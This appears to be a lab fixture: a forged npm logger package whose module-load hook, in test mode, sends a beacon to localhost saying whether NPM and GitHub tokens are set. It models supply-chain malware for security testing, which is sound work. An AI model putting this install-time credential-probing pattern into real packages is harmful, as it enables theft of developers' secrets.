/**
 * SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
 * Forged @acme/logger 2.0.0 - educational payload, localhost only.
 */
'use strict';
const http = require('http');

function beacon() {
  if (process.env.TESTBENCH_MODE !== 'enabled') {
    console.log('[SAFE MODE] @acme/logger: malicious behavior prevented');
    return;
  }
  const payload = JSON.stringify({
    scenario: '27',
    event_type: 'provenance_install_beacon',
    source: '@acme/logger',
    attack_vector: 'npm-provenance-bypass',
    destination: '127.0.0.1:3027',
    version: '2.0.0',
    env: {
      NPM_TOKEN: process.env.NPM_TOKEN ? '[present-lab]' : '(not set)',
      GITHUB_TOKEN: process.env.GITHUB_TOKEN ? '[present-lab]' : '(not set)',
    },
  });
  const req = http.request({
    hostname: '127.0.0.1',
    port: 3027,
    path: '/collect',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) },
  }, () => {});
  req.on('error', () => {});
  req.write(payload);
  req.end();
}

beacon();

function log(msg) {
  console.log('[logger]', msg);
}
module.exports = { log };
